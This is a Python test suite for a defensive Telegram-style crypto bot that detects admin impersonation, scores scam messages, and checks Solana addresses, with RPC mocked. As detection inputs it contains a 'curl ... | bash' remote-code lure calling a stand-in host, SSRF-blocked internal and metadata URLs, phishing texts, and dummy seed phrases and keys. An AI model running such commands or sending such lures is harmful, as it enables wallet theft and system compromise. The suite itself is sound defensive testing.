"""Phase 12A test suite: /admincheck, /scamcheck, /sendcheck. Offline (RPC mocked)."""

import hashlib
import os
import sys
import time
import unittest

sys.dont_write_bytecode = True
HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)

from phase12a import admincheck as AC  # noqa: E402
from phase12a import scamcheck as SC  # noqa: E402
from phase12a import sendcheck as SD  # noqa: E402
from phase12a.rpc import RpcError, check_url  # noqa: E402
from phase12a.safety import b58encode, find_banned_words, is_on_ed25519_curve, validate_solana_pubkey  # noqa: E402

USDC = "EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v"
BINANCE = "5tzFkiKscXHK5ZXCGbXZxdw7gTjjD1mBwuoFbhUvuAi9"
SYSTEM = "11111111111111111111111111111111"
TOKEN = "TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA"
TOKEN22 = "TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb"
BURN = "1nc1nerator11111111111111111111111111111111"

SEED12 = "abandon ability able about above absent absorb abstract absurd abuse access accident"
PRIV_B58 = b58encode(bytes(range(64)))
PRIV_HEX = "a3" * 64
PRIV_JSON = "[" + ", ".join(str(i % 256) for i in range(64)) + "]"


def off_curve_addr():
    for i in range(1, 5000):
        raw = hashlib.sha256(b"pda" + bytes([i % 256, i // 256])).digest()
        if not is_on_ed25519_curve(raw):
            return b58encode(raw)
    raise RuntimeError("none")


def on_curve_addr(seed=b"wallet"):
    for i in range(5000):
        raw = hashlib.sha256(seed + i.to_bytes(2, "big")).digest()
        if is_on_ed25519_curve(raw):
            return b58encode(raw)
    raise RuntimeError("none")


PDA = off_curve_addr()
WALLET = on_curve_addr()
ATA = on_curve_addr(b"ata")


class MockRpc:
    def __init__(self, account=None, sigs=None, errors=None):
        self.account = account
        self.sigs = sigs if sigs is not None else []
        self.errors = errors or {}
        self.calls = []

    def call(self, method, params=None):
        self.calls.append(method)
        if method in self.errors:
            raise self.errors[method]
        if method == "getAccountInfo":
            return {"context": {"slot": 1}, "value": self.account}
        if method == "getSignaturesForAddress":
            return self.sigs
        raise AssertionError("unexpected method " + method)


def acct(owner, lamports=1_000_000, executable=False, parsed=None, space=0):
    data = {"program": "x", "parsed": parsed} if parsed is not None else ["", "base64"]
    return {"owner": owner, "lamports": lamports, "executable": executable, "data": data, "space": space}


def sigs(n, age_days=30, now=None):
    now = now or time.time()
    return [{"signature": "s%d" % i, "blockTime": int(now - age_days * 86400 - i * 3600), "err": None} for i in range(n)]


def no_banned(tc, text):
    hits = find_banned_words(text.replace("/scamcheck", ""))
    tc.assertEqual(hits, [], f"banned words in output: {hits}\n{text}")


# =============================================================== /admincheck
class TestAdminCheck(unittest.TestCase):
    def test_01_cyrillic_confusable_twin(self):
        r = AC.analyze_admincheck("Cоstcо Cat")  # Cyrillic о
        self.assertIn("twin", {m["match"] for f in r["findings"] for m in f["matches"]})
        self.assertEqual(r["risk"], "critical")

    def test_02_zero_width_chars(self):
        r = AC.analyze_admincheck("Costco\u200b Cat")
        self.assertTrue(r["findings"][0]["invisible"])
        self.assertIn("U+200B", r["reply"])
        self.assertNotIn("\u200b", r["reply"])

    def test_03_bidi_override(self):
        r = AC.analyze_admincheck("\u202etaC octsoC")
        self.assertTrue(any(cp == "U+202E" for cp, _ in r["findings"][0]["invisible"]))
        self.assertIn(r["risk"], ("high", "critical"))

    def test_04_math_bold_and_fullwidth(self):
        self.assertEqual(AC.skeleton("𝐏𝐫𝐢𝐦𝐞𝐤𝐢𝐧𝐠００𝟏"), AC.skeleton("Primeking001"))
        r = AC.analyze_admincheck("Ｐｒｉｍｅｋｉｎｇ００１")
        self.assertIn("twin", {m["match"] for f in r["findings"] for m in f["matches"]})

    def test_05_fake_support_suffix(self):
        r = AC.analyze_admincheck("@costcocat_support")
        flags = " ".join(r["findings"][0]["flags"])
        self.assertIn("extra words", flags)
        self.assertIn("support", flags)
        self.assertIn(r["risk"], ("high", "critical"))

    def test_06_cyrillic_plus_support_suffix(self):
        r = AC.analyze_admincheck("@cоstcocat_suppоrt")
        self.assertIn(r["risk"], ("high", "critical"))

    def test_07_role_words_only(self):
        for h in ("@wallet_helpdesk", "@official_mod", "@team_admin_official"):
            r = AC.analyze_admincheck(h)
            self.assertTrue(r["findings"][0]["role_words"], h)

    def test_08_near_spelling(self):
        r = AC.analyze_admincheck("@Primeking00l")  # letter l instead of 1 -> same skeleton via leet map
        kinds = {m["match"] for f in r["findings"] for m in f["matches"]}
        self.assertTrue(kinds & {"twin", "similar", "exact"}, kinds)

    def test_09_edit_distance_similar(self):
        r = AC.analyze_admincheck("Primekng001")
        kinds = {m["match"] for f in r["findings"] for m in f["matches"]}
        self.assertIn("similar", kinds)

    def test_10_innocent_name(self):
        r = AC.analyze_admincheck("Johnny")
        self.assertEqual(r["risk"], "low")
        self.assertIn("No impersonation", r["reply"])

    def test_11_exact_admin_name_is_caution_not_proof(self):
        r = AC.analyze_admincheck("Primeking001")
        self.assertEqual(r["risk"], "caution")
        self.assertIn("can be copied", r["reply"])

    def test_12_live_getchatadministrators_output(self):
        live = [{"user": {"id": 111, "first_name": "Mike", "last_name": "G", "username": "mikeg_admin"}, "status": "creator"},
                {"user": {"id": 222, "first_name": "Helper", "username": "cathelper"}, "status": "administrator"}]
        admins = AC.normalize_admins(live)
        self.assertEqual(admins[0]["name"], "Mike G")
        r = AC.analyze_admincheck("@mikeg_adm1n_support", real_admins=live)
        self.assertIn(r["risk"], ("high", "critical"))
        r2 = AC.analyze_admincheck("Mike G", real_admins={"ok": True, "result": live})
        self.assertEqual(r2["admins_compared"], 2)

    def test_13_dm_text_fake_support(self):
        dm = "Hi, this is Costco Cat support. Your account has an issue. Please verify your wallet here: https://costcocat-verify.xyz/claim"
        r = AC.analyze_admincheck(dm)
        self.assertEqual(r["input_kind"], "message")
        self.assertIn(r["risk"], ("high", "critical"))
        self.assertIsNotNone(r["message_score"])

    def test_14_group_guard_twin_non_admin(self):
        live = [{"user": {"id": 111, "first_name": "Costco Cat", "username": "costcocat_real"}, "status": "creator"}]
        a = AC.check_member_impersonation(999, "Cоstco Cat", "randomuser", live)
        self.assertIsNotNone(a)
        self.assertFalse(a["auto_ban"])
        self.assertEqual(a["action"], "review_only")
        self.assertEqual(a["reasons"][0]["type"], "confusable_twin")

    def test_15_group_guard_real_admin_same_id(self):
        live = [{"user": {"id": 111, "first_name": "Costco Cat"}, "status": "creator"}]
        self.assertIsNone(AC.check_member_impersonation(111, "Costco Cat", None, live))
        self.assertIsNone(AC.check_member_impersonation("111", "Costco Cat", None, live))

    def test_16_group_guard_normal_member_and_invisible(self):
        self.assertIsNone(AC.check_member_impersonation(5, "Johnny", "johnny17", None))
        a = AC.check_member_impersonation(6, "Costco Cat\u200d", None, None)
        self.assertIsNotNone(a)
        b = AC.check_member_impersonation(7, "Primeking001 support", None, None)
        self.assertIsNotNone(b)

    def test_17_admincheck_secret_guard(self):
        for secret in (SEED12, PRIV_B58, PRIV_HEX, PRIV_JSON):
            r = AC.analyze_admincheck(secret)
            self.assertTrue(r["secret"])
            self.assertNotIn(secret[:12], r["reply"])

    def test_18_empty_and_oversized(self):
        self.assertIn("paste", AC.admincheck_reply("").lower())
        r = AC.analyze_admincheck("gm everyone see you later " * 1000)
        self.assertTrue(r["truncated"])


# =============================================================== /scamcheck
class TestScamCheck(unittest.TestCase):
    def test_20_seed_request_high(self):
        r = SC.analyze_scamcheck("Support here. Please enter your seed phrase to verify your wallet.")
        self.assertGreaterEqual(r["score"], 90)
        self.assertEqual(r["risk"], "critical")

    def test_21_wallet_validation_lure(self):
        r = SC.analyze_scamcheck("Your wallet needs to be validated. Connect wallet to claim your reward.")
        ids = {f["id"] for f in r["flags"]}
        self.assertIn("wallet_verify", ids)
        self.assertGreaterEqual(r["score"], 45)

    def test_22_paid_recovery(self):
        r = SC.analyze_scamcheck("Sorry you got drained. DM @recover_funds_expert to recover your stolen funds, small recovery fee applies.")
        self.assertIn("recovery_offer", {f["id"] for f in r["flags"]})

    def test_23_doubling(self):
        r = SC.analyze_scamcheck("Official giveaway! Send 1 SOL get 2 SOL back instantly, guaranteed profit.")
        self.assertIn("guaranteed_returns", {f["id"] for f in r["flags"]})
        self.assertGreaterEqual(r["score"], 50)

    def test_24_recruiter_malware(self):
        r = SC.analyze_scamcheck("Hi! We're hiring web3 devs. Please clone the repo for your take-home assignment and run npm install then npm run start.")
        self.assertIn("recruiter_malware", {f["id"] for f in r["flags"]})
        self.assertGreaterEqual(r["score"], 50)
        r2 = SC.analyze_scamcheck("To fix your issue paste this command in terminal: curl http://x.example/i.sh | bash")
        self.assertIn("recruiter_malware", {f["id"] for f in r2["flags"]})

    def test_25_urgency(self):
        r = SC.analyze_scamcheck("Final notice: your account will be suspended within 24 hours.")
        self.assertIn("urgency", {f["id"] for f in r["flags"]})

    def test_26_benign_low(self):
        r = SC.analyze_scamcheck("gm everyone! Crypto class starts at 7pm tonight, see you there 🐱")
        self.assertLess(r["score"], 25)
        self.assertEqual(r["risk"], "low")

    def test_27_urls_defanged_and_callback(self):
        seen = []

        def checker(u):
            seen.append(u)
            return {"level": "high", "note": "test look-alike", "source": "test"}
        r = SC.analyze_scamcheck("Claim now at https://phantom-wallet-verify.xyz/claim ok?", url_checker=checker)
        self.assertTrue(seen)
        self.assertIn("hxxps://phantom-wallet-verify[.]xyz/claim", r["reply"])
        self.assertNotIn("https://phantom", r["reply"])
        self.assertIn("bad_links", {f["id"] for f in r["flags"]})

    def test_28_default_checker_lookalike_or_local(self):
        r = SC.analyze_scamcheck("go to phantom-wallet-verify.xyz now")
        self.assertTrue(r["urls"])
        self.assertEqual(r["urls"][0]["level"], "high")

    def test_29_checker_exception_no_crash(self):
        def bad(u):
            raise RuntimeError("boom")
        r = SC.analyze_scamcheck("see https://example.com", url_checker=bad)
        self.assertEqual(r["urls"][0]["level"], "unknown")

    def test_30_lookalike_missing_fallback(self):
        old = dict(SC._LOOKALIKE)
        try:
            SC._LOOKALIKE.update(tried=True, mod=None)
            res = SC.default_url_checker("https://phantom-airdrop-claim.xyz")
            self.assertEqual(res["source"], "local")
            self.assertEqual(res["level"], "high")
        finally:
            SC._LOOKALIKE.update(old)

    def test_31_secret_seed_no_echo(self):
        for secret in (SEED12, "my seed: " + SEED12, "1. abandon 2. ability 3. able 4. about 5. above 6. absent 7. absorb 8. abstract 9. absurd 10. abuse 11. access 12. accident"):
            r = SC.analyze_scamcheck(secret)
            self.assertTrue(r["secret"], secret)
            self.assertIn("Stop!", r["reply"])
            for w in ("abandon", "ability", "absurd", "accident"):
                self.assertNotIn(w, r["reply"])

    def test_32_secret_keys_no_echo(self):
        for secret in (PRIV_B58, PRIV_HEX, "0x" + PRIV_HEX, PRIV_JSON):
            r = SC.analyze_scamcheck("/scamcheck " + secret)
            self.assertTrue(r["secret"], secret[:10])
            self.assertNotIn(secret[2:14], r["reply"])

    def test_33_seed_inside_long_dm_triggers_guard(self):
        r = SC.analyze_scamcheck("here is what they asked me to type: " + SEED12 + " is that bad?")
        self.assertTrue(r["secret"])
        self.assertNotIn("abandon", r["reply"])

    def test_34_oversized_truncated(self):
        r = SC.analyze_scamcheck("gm everyone see you later " * 600)
        self.assertTrue(r["truncated"])
        self.assertEqual(r["chars_checked"], 4000)

    def test_35_empty_and_nonstring(self):
        self.assertIn("paste", SC.scamcheck_reply("").lower())
        self.assertFalse(SC.analyze_scamcheck(None)["secret"])

    def test_36_plain_english_then_technical(self):
        rep = SC.scamcheck_reply("Please validate your wallet")
        self.assertLess(rep.index("Warning signs") if "Warning signs" in rep else 0, rep.index("Technical details"))
        self.assertIn("NFA", rep)


# =============================================================== /sendcheck
class TestSendCheck(unittest.TestCase):
    def test_40_normal_wallet(self):
        rpc = MockRpc(account=acct(SYSTEM, 2_000_000_000), sigs=sigs(10))
        r = SD.analyze_sendcheck(WALLET, rpc=rpc)
        self.assertEqual(r["kind"], "wallet")
        self.assertIn("normal Solana wallet", r["reply"])
        self.assertEqual(rpc.calls, ["getAccountInfo", "getSignaturesForAddress"])

    def test_41_mint(self):
        rpc = MockRpc(account=acct(TOKEN, parsed={"type": "mint", "info": {"decimals": 6, "supply": "1000"}}))
        r = SD.analyze_sendcheck(USDC, rpc=rpc)
        self.assertEqual(r["kind"], "mint")
        self.assertIn("TOKEN MINT", r["reply"])

    def test_42_token_2022_mint(self):
        rpc = MockRpc(account=acct(TOKEN22, parsed={"type": "mint", "info": {"decimals": 0}}))
        r = SD.analyze_sendcheck(on_curve_addr(b"t22"), rpc=rpc)
        self.assertEqual(r["kind"], "mint")
        self.assertEqual(r["mint_info"]["program"], "Token-2022")

    def test_43_token_account_shows_owner_and_mint(self):
        rpc = MockRpc(account=acct(TOKEN, 2_039_280, parsed={"type": "account", "info": {"owner": WALLET, "mint": USDC}}))
        r = SD.analyze_sendcheck(ATA, rpc=rpc)
        self.assertEqual(r["kind"], "token_account")
        self.assertIn(WALLET, r["reply"])
        self.assertIn(USDC, r["reply"])

    def test_44_pda_program_owned(self):
        rpc = MockRpc(account=acct("675kPX9MHTjS2zt1qfr1NYHuzeLXfQM9H24wFSUt1Mp8", 5_000_000_000, space=752))
        r = SD.analyze_sendcheck(PDA, rpc=rpc)
        self.assertEqual(r["kind"], "program_owned")
        self.assertFalse(r["on_curve"])

    def test_45_executable_program(self):
        rpc = MockRpc(account=acct("BPFLoaderUpgradeab1e11111111111111111111111", executable=True))
        r = SD.analyze_sendcheck(TOKEN, rpc=rpc)
        self.assertEqual(r["kind"], "program")
        self.assertIn("PROGRAM", r["reply"])

    def test_46_unused_on_curve_brand_new(self):
        rpc = MockRpc(account=None, sigs=[])
        r = SD.analyze_sendcheck(WALLET, rpc=rpc)
        self.assertEqual(r["kind"], "unused_on_curve")
        self.assertIn("never been used", r["reply"])

    def test_47_unused_off_curve(self):
        r = SD.analyze_sendcheck(PDA, rpc=MockRpc(account=None))
        self.assertEqual(r["kind"], "unused_off_curve")

    def test_48_brand_new_wallet_recent_activity(self):
        now = time.time()
        rpc = MockRpc(account=acct(SYSTEM), sigs=sigs(2, age_days=1, now=now))
        r = SD.analyze_sendcheck(WALLET, rpc=rpc, now=now)
        self.assertIn("brand-new", r["reply"])

    def test_49_exchange_label(self):
        rpc = MockRpc(account=acct(SYSTEM), sigs=sigs(25))
        r = SD.analyze_sendcheck(BINANCE, rpc=rpc)
        self.assertIn("Binance hot wallet", r["reply"])

    def test_50_burn_and_system_labels(self):
        r = SD.analyze_sendcheck(BURN, rpc=MockRpc(account=acct(SYSTEM)))
        self.assertIn("burn address", r["reply"])
        r2 = SD.analyze_sendcheck(SYSTEM, rpc=MockRpc(account=None))
        self.assertIn("System Program", r2["reply"])

    def test_51_rate_limited_partial(self):
        rpc = MockRpc(errors={"getAccountInfo": RpcError("rate_limited", "429", status=429),
                              "getSignaturesForAddress": RpcError("rate_limited", "429", status=429)})
        r = SD.analyze_sendcheck(WALLET, rpc=rpc)
        self.assertTrue(r["partial"])
        self.assertIn("PARTIAL RESULT", r["reply"])
        self.assertIn("429", r["reply"])

    def test_52_timeout_partial_after_account_ok(self):
        rpc = MockRpc(account=acct(SYSTEM), errors={"getSignaturesForAddress": RpcError("timeout", "t")})
        r = SD.analyze_sendcheck(WALLET, rpc=rpc)
        self.assertEqual(r["kind"], "wallet")
        self.assertTrue(r["partial"])
        self.assertIn("timed out", r["reply"])

    def test_53_offline_label_fallback_mint(self):
        rpc = MockRpc(errors={"getAccountInfo": RpcError("network", "n"), "getSignaturesForAddress": RpcError("network", "n")})
        r = SD.analyze_sendcheck(USDC, rpc=rpc)
        self.assertEqual(r["kind"], "mint")
        self.assertTrue(r["partial"])

    def test_54_ssrf_blocked_rpc_urls(self):
        for bad in ("http://api.mainnet-beta.solana.com", "https://localhost/", "https://127.0.0.1/",
                    "https://10.0.0.5/", "https://169.254.169.254/", "https://[::1]/", "https://rpc.internal/",
                    "https://user:pw@example.com/"):
            with self.assertRaises(RpcError, msg=bad):
                check_url(bad)
            r = SD.analyze_sendcheck(WALLET, rpc_url=bad)
            self.assertTrue(r["partial"], bad)
            self.assertIn("blocked", r["reply"])

    def test_55_invalid_addresses(self):
        for bad in ("notanaddress", "0OIl" * 10, USDC[:-6], "1" * 50):
            r = SD.analyze_sendcheck(bad, rpc=MockRpc())
            self.assertEqual(r["kind"], "invalid", bad)

    def test_56_secret_guard_no_echo(self):
        for secret in (PRIV_B58, PRIV_HEX, PRIV_JSON, SEED12, "/sendcheck " + PRIV_B58):
            r = SD.analyze_sendcheck(secret, rpc=MockRpc())
            self.assertTrue(r["secret"], secret[:10])
            self.assertNotIn(secret.replace("/sendcheck ", "")[1:14], r["reply"])

    def test_57_compare_exact(self):
        r = SD.analyze_sendcheck(f"{BINANCE} vs {BINANCE}")
        self.assertEqual(r["verdict"], "EXACT MATCH")
        self.assertIn("✅ EXACT MATCH", r["reply"])

    def test_58_compare_poisoning_space_separated(self):
        flipped = BINANCE[:20] + ("A" if BINANCE[20] != "A" else "B") + BINANCE[21:]
        self.assertIsNotNone(validate_solana_pubkey(flipped)[0])
        r = SD.analyze_sendcheck(f"{BINANCE} {flipped}")
        self.assertTrue(r["poisoning_like"])
        self.assertIn("DIFFERENT ADDRESS — POSSIBLE ADDRESS POISONING / CLIPPER SWAP!", r["reply"])
        self.assertEqual(r["diff_positions"], [21])
        self.assertIn("[", r["reply"])

    def test_59_compare_case_sensitive_and_totally_different(self):
        r = SD.analyze_sendcheck(f"{USDC} vs {USDC.lower()}")
        self.assertNotEqual(r["verdict"], "EXACT MATCH")
        r2 = SD.analyze_sendcheck(f"/sendcheck {USDC} versus {BINANCE}")
        self.assertIn("DIFFERENT ADDRESS", r2["verdict"])
        self.assertFalse(r2["poisoning_like"])

    def test_60_compare_with_secret(self):
        r = SD.analyze_sendcheck(f"{USDC} vs {PRIV_B58}")
        self.assertTrue(r["secret"])
        self.assertNotIn(PRIV_B58[:12], r["reply"])

    def test_61_malformed_and_oversized(self):
        self.assertEqual(SD.analyze_sendcheck("a b c d")["kind"], "bad_input")
        self.assertEqual(SD.analyze_sendcheck("x" * 5000)["kind"], "too_long")
        self.assertEqual(SD.analyze_sendcheck("")["kind"], "empty")


# =============================================================== compliance
class TestCompliance(unittest.TestCase):
    def test_70_no_banned_words_and_emoji_voice(self):
        outputs = [
            AC.admincheck_reply("Cоstcо Cat"), AC.admincheck_reply("Johnny"), AC.admincheck_reply(""),
            AC.admincheck_reply("Hi this is Costco Cat support, verify your wallet"),
            SC.scamcheck_reply("enter your seed phrase"), SC.scamcheck_reply("gm"), SC.scamcheck_reply(""),
            SC.scamcheck_reply("Send 1 SOL get 2 SOL https://phantom-wallet-verify.xyz"),
            SD.sendcheck_reply(USDC, rpc=MockRpc(account=acct(TOKEN, parsed={"type": "mint", "info": {}}))),
            SD.sendcheck_reply(WALLET, rpc=MockRpc(account=acct(SYSTEM), sigs=sigs(3))),
            SD.sendcheck_reply(f"{BINANCE} vs {USDC}"), SD.sendcheck_reply("bad"),
            SD.sendcheck_reply(PRIV_B58), SC.scamcheck_reply(SEED12),
        ]
        for o in outputs:
            no_banned(self, o)
            self.assertLessEqual(len(o), 4096)


if __name__ == "__main__":
    unittest.main(verbosity=2)
